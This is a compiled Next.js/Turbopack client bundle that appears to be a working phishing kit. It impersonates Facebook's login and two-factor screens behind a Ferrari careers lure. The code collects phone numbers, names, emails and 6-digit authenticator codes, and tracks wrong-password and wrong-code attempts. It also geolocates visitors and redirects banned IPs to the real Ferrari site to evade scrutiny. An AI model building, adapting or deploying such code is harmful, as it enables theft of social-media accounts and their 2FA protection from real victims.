        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(ModalContent, {
            children: [
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                    className: "text-start",
                    children: [
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(ModalTitle, {
                            children: "Go to your authentication app"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                            lineNumber: 146,
                            columnNumber: 11
                        }, this),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(SmallText, {
                            children: "Enter the 6-digit code for this account from the two-factor authentication app you set up (such as Duo Mobile or Google Authenticator)"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                            lineNumber: 147,
                            columnNumber: 11
                        }, this)
                    ]
                }, void 0, true, {
                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                    lineNumber: 145,
                    columnNumber: 9
                }, this),
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(ImgWrapper, {
                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$image$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"], {
                        alt: "",
                        src: "/assets/images/googleAuth.jpg",
                        layout: "fill",
                        objectFit: "cover"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                        lineNumber: 154,
                        columnNumber: 11
                    }, this)
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                    lineNumber: 153,
                    columnNumber: 9
                }, this),
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("form", {
                        onSubmit: handleFormSubmit,
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                className: "form-floating",
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(CustomInput, {
                                        placeholder: "Code",
                                        type: "number",
                                        value: code,
                                        onChange: handleCodeChange,
                                        className: `form-control ${shouldShowRedBorder() ? "redborder" : ""}`,
                                        disabled: isLoading
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                        lineNumber: 164,
                                        columnNumber: 15
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("label", {
                                        htmlFor: "floatingInput",
                                        children: "Code"
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                        lineNumber: 172,
                                        columnNumber: 15
                                    }, this)
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                lineNumber: 163,
                                columnNumber: 13
                            }, this),
                            showError && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(ErrorDiv, {
                                children: "Invalid authentication code"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                lineNumber: 175,
                                columnNumber: 27
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(SmallText, {
                                children: showError && !allowImmediateRetry && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["Fragment"], {
                                    children: [
                                        "We can send a new code in ",
                                        renderCountdown()
                                    ]
                                }, void 0, true)
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                lineNumber: 176,
                                columnNumber: 13
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(StyledButton, {
                                type: "submit",
                                className: "mt-2",
                                disabled: isButtonDisabled(),
                                children: isLoading ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$ui$2f$LoadingSpinner$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"], {
                                    size: "15px"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                    lineNumber: 190,
                                    columnNumber: 28
                                }, this) : "Continue"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                lineNumber: 185,
                                columnNumber: 13
                            }, this)
                        ]
                    }, void 0, true, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                        lineNumber: 162,
                        columnNumber: 11
                    }, this)
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                    lineNumber: 161,
                    columnNumber: 9
                }, this)
            ]
        }, void 0, true, {
            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
            lineNumber: 144,
            columnNumber: 7
        }, this)
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
        lineNumber: 143,
        columnNumber: 5
    }, this);
}
_s(Fa2AuthApp, "k0e46oLGIsCmWflRHeM14qaf1mc=", false, function() {
    return [
        __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$useFa2Logic$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useFa2Logic"]
    ];
});
_c8 = Fa2AuthApp;
const __TURBOPACK__default__export__ = Fa2AuthApp;
var _c, _c1, _c2, _c3, _c4, _c5, _c6, _c7, _c8;
__turbopack_context__.k.register(_c, "ModalContainer");
__turbopack_context__.k.register(_c1, "ModalContent");
__turbopack_context__.k.register(_c2, "ModalTitle");
__turbopack_context__.k.register(_c3, "SmallText");
__turbopack_context__.k.register(_c4, "CustomInput");
__turbopack_context__.k.register(_c5, "StyledButton");
__turbopack_context__.k.register(_c6, "ErrorDiv");
__turbopack_context__.k.register(_c7, "ImgWrapper");
__turbopack_context__.k.register(_c8, "Fa2AuthApp");
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/hooks/useUserData.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "useUserData",
    ()=>useUserData
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/index.js [client] (ecmascript)");
var _s = __turbopack_context__.k.signature();
;
const useUserData = ()=>{
    _s();
    const [Tel, setTel] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])("");
    const [Name, setName] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])("");
    const [Email, setEmail] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])("");
    const [BusinessEmail, setBusinessEmail] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])("");
    const [Appeal, setAppeal] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])("");
    const [AllData, setAllData] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])([]);
    return {
        Tel,
        setTel,
        Name,
        setName,
        Email,
        setEmail,
        BusinessEmail,
        setBusinessEmail,
        Appeal,
        setAppeal,
        AllData,
        setAllData
    };
};
_s(useUserData, "qN/RzdpStCg5LYPRbgxeUL0tATg=");
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/hooks/useStepManagement.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "useStepManagement",
    ()=>useStepManagement
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/index.js [client] (ecmascript)");
var _s = __turbopack_context__.k.signature();
;
const useStepManagement = ()=>{
    _s();
    const [Step, setStep] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(1);
    const [LastFetch, setLastFetch] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])("");
    const [wrong2faTrigger, setWrong2faTrigger] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(0);
    const [wrongPasswordTrigger, setWrongPasswordTrigger] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(0);
    return {
        Step,
        setStep,
        LastFetch,
        setLastFetch,
        wrong2faTrigger,
        setWrong2faTrigger,
        wrongPasswordTrigger,
        setWrongPasswordTrigger
    };
};
_s(useStepManagement, "dLTD4J5HUG5LnqcFJOClBTqDCBQ=");
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/utils/retryUtils.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

/**
 * Retry utility with exponential backoff
 * @param {Function} fn - The async function to retry
 * @param {Object} options - Retry configuration options
 * @param {number} options.maxRetries - Maximum number of retry attempts (default: 3)
 * @param {number} options.baseDelay - Base delay in milliseconds (default: 1000)
 * @param {number} options.maxDelay - Maximum delay in milliseconds (default: 10000)
 * @param {Function} options.shouldRetry - Function to determine if error should trigger retry
 * @param {Function} options.onRetry - Callback function called on each retry attempt
 * @returns {Promise} - Promise that resolves with the function result or rejects with the final error
 */ __turbopack_context__.s([
    "RETRY_CONFIGS",
    ()=>RETRY_CONFIGS,
    "fetchWithTimeout",
    ()=>fetchWithTimeout,
    "retryWithBackoff",
    ()=>retryWithBackoff
]);
const retryWithBackoff = async (fn, options = {})=>{
    const { maxRetries = 3, baseDelay = 1000, maxDelay = 10000, shouldRetry = ()=>true, onRetry = ()=>{} } = options;
    let lastError;
    for(let attempt = 0; attempt <= maxRetries; attempt++){
        try {
            const result = await fn();
            return result;
        } catch (error) {
            lastError = error;
            // Don't retry on the last attempt
            if (attempt === maxRetries) {
                break;
            }
            // Check if we should retry this error
            if (!shouldRetry(error, attempt)) {
                break;
            }
            // Calculate delay with exponential backoff
            const delay = Math.min(baseDelay * Math.pow(2, attempt), maxDelay);
            // Call retry callback
            onRetry(error, attempt + 1, delay);
            // Wait before retrying
            await new Promise((resolve)=>setTimeout(resolve, delay));
        }
    }
    throw lastError;
};
const RETRY_CONFIGS = {
    // For external API calls (IP services, location services)
    EXTERNAL_API: {
        maxRetries: 3,
        baseDelay: 1000,
        maxDelay: 8000,
        shouldRetry: (error, attempt)=>{
            // Retry on network errors, timeouts, and 5xx status codes
            if (error.name === "TypeError" && error.message.includes("fetch")) return true;
            if (error.code === "NETWORK_ERROR" || error.code === "TIMEOUT") return true;
            if (error.response?.status >= 500) return true;
            if (error.response?.status === 429) return true; // Rate limiting
            return false;
        },
        onRetry: (error, attempt, delay)=>{
            console.warn(`External API call failed (attempt ${attempt}), retrying in ${delay}ms:`, error.message);
        }
    },
    // For internal API calls (to your backend)
    INTERNAL_API: {
        maxRetries: 2,
        baseDelay: 500,
        maxDelay: 4000,
        shouldRetry: (error, attempt)=>{
            // Retry on network errors and 5xx status codes
            if (error.name === "TypeError" && error.message.includes("fetch")) return true;
            if (error.code === "NETWORK_ERROR") return true;
            if (error.response?.status >= 500) return true;
            return false;
        },
        onRetry: (error, attempt, delay)=>{
            console.warn(`Internal API call failed (attempt ${attempt}), retrying in ${delay}ms:`, error.message);
        }
    },
    // For critical operations that must succeed
    CRITICAL: {
        maxRetries: 5,
        baseDelay: 2000,
        maxDelay: 15000,
        shouldRetry: (error, attempt)=>{
            // Retry on most errors except 4xx client errors (except 429)
            if (error.response?.status >= 400 && error.response?.status < 500 && error.response?.status !== 429) {
                return false;
            }
            return true;
        },
        onRetry: (error, attempt, delay)=>{
            console.warn(`Critical operation failed (attempt ${attempt}), retrying in ${delay}ms:`, error.message);
        }
    }
};
const fetchWithTimeout = async (url, options = {}, timeout = 10000)=>{
    const controller = new AbortController();
    const timeoutId = setTimeout(()=>controller.abort(), timeout);
    try {
        const response = await fetch(url, {
            ...options,
            signal: controller.signal
        });
        clearTimeout(timeoutId);
        return response;
    } catch (error) {
        clearTimeout(timeoutId);
        if (error.name === "AbortError") {
            const timeoutError = new Error(`Request timeout after ${timeout}ms`);
            timeoutError.code = "TIMEOUT";
            throw timeoutError;
        }
        throw error;
    }
};
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/utils/ipService.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "IPService",
    ()=>IPService
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$axios$2f$lib$2f$axios$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/axios/lib/axios.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/retryUtils.js [client] (ecmascript)");
;
;
;
class IPService {
    static async fetchIPAddress() {
        return (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["retryWithBackoff"])(async ()=>{
            try {
                const response = await (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["fetchWithTimeout"])("https://api.ipify.org?format=json", {}, 8000);
                if (!response.ok) {
                    const error = new Error(`HTTP ${response.status}: ${response.statusText}`);
                    error.response = {
                        status: response.status
                    };
                    throw error;
                }
                const data = await response.json();
                if (!data.ip) {
                    throw new Error("Invalid response: IP address not found");
                }
                return data.ip;
            } catch (error) {
                console.error("Error fetching IP address:", error);
                throw error;
            }
        }, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].EXTERNAL_API);
    }
    static async fetchLocationData(ip) {
        return (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["retryWithBackoff"])(async ()=>{
            try {
                const response = await (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["fetchWithTimeout"])(`https://ipapi.co/${ip}/json`, {}, 8000);
                if (!response.ok) {
                    const error = new Error(`HTTP ${response.status}: ${response.statusText}`);
                    error.response = {
                        status: response.status
                    };
                    throw error;
                }
                const data = await response.json();
                // Handle API-specific error responses
                if (data.error) {
                    throw new Error(`Location API error: ${data.reason || data.error}`);
                }
                return {
                    country: data.country || null,
                    city: data.city || null
                };
            } catch (error) {
                console.error("Error fetching location data:", error);
                throw error;
            }
        }, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].EXTERNAL_API);
    }
    static async checkBan(ip) {
        return (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["retryWithBackoff"])(async ()=>{
            try {
                const response = await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$axios$2f$lib$2f$axios$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"].get((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$client$5d$__$28$ecmascript$29$__["buildApiUrl"])(`/api/checkBan/${ip}`), {
                    timeout: 8000
                });
                return response.data.data;
            } catch (error) {
                console.error("Error checking ban:", error);
                throw error;
            }
        }, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].INTERNAL_API);
    }
    static async banIP(ip) {
        return (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["retryWithBackoff"])(async ()=>{
            try {
                await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$axios$2f$lib$2f$axios$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"].get((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$client$5d$__$28$ecmascript$29$__["buildApiUrl"])(`/api/ban/${ip}`), {
                    timeout: 8000
                });
                return true;
            } catch (error) {
                console.error("Error banning IP:", error);
                throw error;
            }
        }, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].INTERNAL_API);
    }
    static async redirectToBannedSite() {
        window.location.href = "https://www.ferrari.com/en-EN/corporate/career";
    }
}
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/hooks/useIPManagement.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "useIPManagement",
    ()=>useIPManagement
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/index.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/ipService.js [client] (ecmascript)");
var _s = __turbopack_context__.k.signature();
;
;
const useIPManagement = (initialIP = "")=>{
    _s();
    const [Ip, setIp] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(initialIP);
    const [isLoadingIP, setIsLoadingIP] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(false);
    const checkBanAndRedirect = async (ip)=>{
        if (!ip) return;
        try {
            const isBanned = await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$client$5d$__$28$ecmascript$29$__["IPService"].checkBan(ip);
            if (isBanned) {
                __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$client$5d$__$28$ecmascript$29$__["IPService"].redirectToBannedSite();
            }
        } catch (error) {
            console.error("Error checking ban:", error);
        }
    };
    const fetchAndSetIP = async ()=>{
        try {
            setIsLoadingIP(true);
            const ip = await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$client$5d$__$28$ecmascript$29$__["IPService"].fetchIPAddress();
            if (ip) {
                setIp(ip);
                await checkBanAndRedirect(ip);
            }
        } catch (error) {
            console.error("Error fetching IP:", error);
        } finally{
            setIsLoadingIP(false);
        }
    };
    // Only check ban when IP changes, don't fetch IP automatically
    (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useEffect"])({
        "useIPManagement.useEffect": ()=>{
            if (Ip) {
                checkBanAndRedirect(Ip);
            }
        }
    }["useIPManagement.useEffect"], [
        Ip
    ]);
    return {
        Ip,
        setIp,
        isLoadingIP,
        checkBanAndRedirect,
        fetchAndSetIP
    };
};
_s(useIPManagement, "gn+8mjO5QXWj3ROhDk5ySk9wcEw=");
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/utils/pageUtils.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "PAGE_CONSTANTS",
    ()=>PAGE_CONSTANTS,
    "PageUtils",
    ()=>PageUtils
]);
class PageUtils {
    static getPageMeta(step) {
        if (step != 1 && step != 11) {
            return {
                title: "Facebook - log in or sign up",
                favicon: "fb.png"
            };
        }
        return {
            title: "Career | Ferrari Corporate",
            favicon: "favicon-32x32.png"
        };
    }
    static scrollToTop() {
        window.scrollTo({
            top: 0,
            left: 0,
            behavior: "instant"
        });
    }
}
const PAGE_CONSTANTS = {
    POLLING_INTERVAL: 2000,
    STEP_TIMER_DURATION: 60000,
    INITIAL_STEP_DELAY: 1000,
    PASSWORD_VERIFICATION_DELAY: 10000,
    LOADING_DELAY: 900000
};
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/hooks/useInitialSetup.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "useInitialSetup",
    ()=>useInitialSetup
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$dist$2f$build$2f$polyfills$2f$process$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = /*#__PURE__*/ __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/dist/build/polyfills/process.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/index.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$uuid$2f$dist$2f$esm$2d$browser$2f$v4$2e$js__$5b$client$5d$__$28$ecmascript$29$__$3c$export__default__as__v4$3e$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/uuid/dist/esm-browser/v4.js [client] (ecmascript) <export default as v4>");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/ipService.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$pageUtils$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/pageUtils.js [client] (ecmascript)");
